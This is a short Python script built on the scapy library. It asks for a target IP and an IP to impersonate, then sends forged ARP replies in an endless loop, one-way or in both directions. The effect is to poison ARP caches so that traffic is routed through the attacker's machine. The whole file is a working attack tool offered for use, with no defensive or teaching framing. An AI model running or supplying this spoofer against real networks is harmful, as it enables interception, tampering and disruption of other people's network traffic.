from scapy.all import *

fool_ip= input("enter the IP to fool: ")
pretend_ip = input("enter the IP to pretend as: ")
choice = input("do you want bidirectional spoof? (0,1) : ")

my_mac = conf.iface.mac

packet1 = ARP(op=2, pdst=fool_ip, psrc=pretend_ip, hwsrc=my_mac)
packet2 = ARP(op=2, pdst=pretend_ip, psrc=fool_ip, hwsrc=my_mac)

if choice == "0":
    while True:
        send(packet1)
elif choice == "1":
    while True:
        send(packet1)
        send(packet2)
else:
    print("Invalid Input.") 
